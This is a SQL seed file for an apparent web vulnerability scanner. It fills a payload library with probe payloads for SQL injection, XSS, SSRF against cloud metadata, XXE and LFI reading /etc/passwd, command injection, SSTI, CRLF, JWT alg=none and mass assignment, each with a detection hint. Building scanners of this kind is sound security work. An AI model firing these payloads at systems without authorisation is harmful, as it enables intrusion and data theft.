-- Step 8 seed exemplars: at least one payload per major class+tech so the
-- authoring path has shape to imitate. Seed rows are data, like any other;
-- authored rows start at confidence 0.3 and earn promotion only via hits.
INSERT INTO payload_library (class, tech, param_type, payload, encoding, requires, mutates, oob, verify_hint, expected_signal, confidence, author, source) VALUES
('sqli', '{mysql}', '{query}', ''' OR ''1''=''1', 'raw', '{}', false, false, 'compare baseline vs attack row counts / error strings', 'extra rows or SQL error in response', 0.6, 'seed', 'seed'),
('sqli', '{mysql}', '{query}', '1'' UNION SELECT NULL,@@version,NULL-- -', 'raw', '{}', false, false, 'look for version string in response body', 'mysql version banner reflected', 0.6, 'seed', 'seed'),
('xss', '{}', '{query}', '<svg/onload=alert(1)>', 'url', '{}', false, false, 'reflection context check; use identity_diff for stored/authz variants', 'payload reflected unencoded', 0.6, 'seed', 'seed'),
('ssrf', '{}', '{query}', 'http://169.254.169.254/latest/meta-data/', 'raw', '{oob}', false, true, 'OOB callback or metadata keys (ami-id, instance-id) in response', 'cloud metadata content or OOB hit', 0.6, 'seed', 'seed'),
('xxe', '{php,java,.net}', '{body}', '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>', 'raw', '{}', false, false, 'response contains passwd entries or file content', 'file content in XML response', 0.6, 'seed', 'seed'),
('lfi', '{php,java}', '{query}', '../../../../etc/passwd%00', 'url', '{}', false, false, 'response contains root:x:0:0', 'passwd contents reflected', 0.6, 'seed', 'seed'),
('cmdi', '{}', '{query}', ';id', 'raw', '{}', false, false, 'response contains uid= digit pattern', 'command output uid=...', 0.6, 'seed', 'seed'),
('ssti', '{jinja2,twig}', '{query}', '{{7*7}}', 'raw', '{}', false, false, 'response contains 49 where input was', 'evaluated expression result', 0.6, 'seed', 'seed'),
('open_redirect', '{}', '{query}', 'https://example.com/', 'url', '{}', false, false, 'Location header or meta refresh to external host', 'redirect to attacker host', 0.6, 'seed', 'seed'),
('crlf', '{}', '{query}', '%0d%0aX-Injected:%20yes', 'url', '{}', false, false, 'response headers contain injected header', 'injected response header present', 0.6, 'seed', 'seed'),
('auth_bypass', '{}', '{header}', 'null', 'raw', '{}', false, false, 'endpoint returns 200 with null/false credential where baseline 401', 'auth bypass on protected endpoint', 0.5, 'seed', 'seed'),
('jwt', '{}', '{header}', 'alg=none unsigned token', 'raw', '{}', false, false, 'jwt_tool verify; protected endpoint accepts unsigned token', '200 on admin endpoint with alg=none', 0.5, 'seed', 'seed'),
('graphql', '{}', '{body}', '{"query":"{__schema{types{name}}}"}', 'raw', '{}', false, false, 'introspection returns type names', 'schema types in response', 0.6, 'seed', 'seed'),
('mass_assignment', '{}', '{body}', '{"role":"admin","is_admin":true}', 'raw', '{json}', true, false, 're-login or profile read shows elevated role', 'privilege fields accepted', 0.5, 'seed', 'seed'),
('hpp', '{}', '{query}', 'a=1&a=2', 'raw', '{}', false, false, 'parameter pollution changes parsed value (last-wins vs first-wins)', 'duplicate param behavior differs', 0.4, 'seed', 'seed')
ON CONFLICT DO NOTHING;
